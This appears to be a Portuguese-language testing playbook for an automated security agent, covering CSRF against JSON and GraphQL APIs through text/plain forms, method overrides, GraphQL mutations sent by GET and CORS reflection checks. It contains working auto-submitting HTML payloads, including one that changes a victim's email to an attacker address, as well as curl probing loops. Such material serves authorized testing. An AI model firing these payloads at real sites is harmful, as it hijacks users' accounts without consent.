---
title: CSRF — JSON, Content-Type, métodos e APIs
tags: [csrf, json, content-type, text-plain, method-override, graphql, rest, cors]
upstream: hexbrainai.com class=CSRF (HackerOne #1122408, #245346, #997615, #1483327, #975983, #44146)
---

# CSRF — JSON, Content-Type, métodos e APIs

> "A API só aceita JSON" não é defesa: `text/plain` e `application/x-www-form-
> urlencoded` são **simple requests** (sem preflight) e o servidor pode aceitar o
> corpo mesmo assim. Também exploramos troca de método, overrides e GraphQL.

## Quando usar

- A ação é em API (`/api/v1/...`) que "espera JSON".
- A UI usa POST mas há GET/PUT/PATCH/DELETE alternativos.
- O endpoint é GraphQL e aceita GET (mutations via GET).

## 1. JSON CSRF via `text/plain`

Um `<form>` não envia `application/json`, mas envia `text/plain` com corpo
controlado. Se o backend parseia o corpo independentemente do Content-Type:

```html
<form action="https://ALVO/api/v1/user/email" method="POST"
      enctype="text/plain">
  <input name='{"email":"attacker@evil.test","x":"' value='"}'>
</form>
<script>document.forms[0].submit()</script>
```

O corpo vira `{"email":"attacker@evil.test","x":"="}` — JSON válido. Caso #245346
(WakaTime): JSON CSRF no POST de heartbeats.

Também teste `application/x-www-form-urlencoded` com JSON no valor, e
`Content-Type` ausente.

## 2. Troca de método / method override

```bash
for m in GET POST PUT PATCH DELETE; do
  curl -s -o /dev/null -w "$m %{http_code}\n" -X $m -b "$COOKIE" \
    -H 'Content-Type: application/json' -d '{"email":"a@evil.test"}' \
    "https://ALVO/api/v1/user"
done
# override via header/param
curl -s -b "$COOKIE" -X POST -H 'X-HTTP-Method-Override: PUT' ...
curl -s -b "$COOKIE" -X POST "https://ALVO/api/v1/user?_method=PUT" ...
```

Caso #415238 (GitLab): admin runner pause/resume por GET.

## 3. GraphQL mutations via GET

Caso #1122408 (GitLab): POST exigia `X-CSRF-Token`, mas **GET** não era checado.
Mutation no querystring:

```html
<form action="https://ALVO/api/graphql/" method="GET" id="f">
  <input name="query" value="mutation { createSnippet(input:{title:&quot;x&quot;}) { errors } }">
</form>
<script>document.getElementById('f').submit()</script>
```

Teste: envie a mutation por GET (query na URL) e por `Content-Type: text/plain`.

## 4. CORS mal configurado habilita "CSRF com resposta"

Se `Access-Control-Allow-Origin` reflete a origem com
`Access-Control-Allow-Credentials: true`, um `fetch` cross-origin lê a resposta
e executa a ação. Caso #975983 (Safari + Referer frouxo) e #44146 (Vimeo API).

```bash
curl -s -o /dev/null -D - -H 'Origin: https://evil.test' \
  "https://ALVO/api/me" | grep -i 'access-control'
```

## 5. Form-encoded onde o servidor espera JSON

Muitos frameworks fazem `JSON.parse(body)` só quando o Content-Type é JSON; se o
endpoint aceita form e mapeia campos, o CSRF é trivial (form normal). Sempre
teste os três Content-Types.

## 6. Anti-padrões que "parecem" proteção

| Anti-padrão | Por que falha |
|---|---|
| Exigir `application/json` | `text/plain` sem preflight |
| Exigir `X-Requested-With` | só protege se o servidor realmente checar |
| Token no header `X-CSRF-Token` | se o endpoint aceita o token também via form/GET |
| `Authorization: Bearer` | se o token está em cookie (não header), o browser envia |

## Evidência mínima (`record_finding`)

- `evidence`: request cross-origin com `text/plain`/GET que produziu efeito,
  com o corpo exato e a resposta.
- `control_evidence`: o mesmo request com Content-Type que o servidor rejeita,
  provando que o bypass foi o Content-Type/método.
- `confidence`: `high` com efeito observado; `medium` se só o status.

## Cobertura (`record_coverage`)

- `text-plain` — corpo JSON via text/plain aceito?
- `metodo` — GET/PUT/PATCH/DELETE sem token?
- `override` — `_method`/`X-HTTP-Method-Override`?
- `graphql-get` — mutation via GET?
- `cors` — ACAO reflete origem com credenciais?

## Falsos positivos e kill signals

- Backend valida Content-Type **e** rejeita `text/plain` → sem bypass.
- Mutation via GET retorna 405/erro de método → sem achado.
- CORS reflete origem mas **sem** `Allow-Credentials` → sem leitura de resposta
  (mas CSRF "cego" pode ainda valer — ver skill de metodologia).
- Header `X-Requested-With` realmente checado no servidor → bloqueia form.
- Token de API em header `Authorization` (não cookie) → não é CSRF.

## Orçamento e parada

- Teste os 3 Content-Types e GET no mesmo endpoint (4 requests).
- Se o backend é estrito em Content-Type + método + token, registre e siga.
- Um bypass confirmado basta; não repita em toda a API.
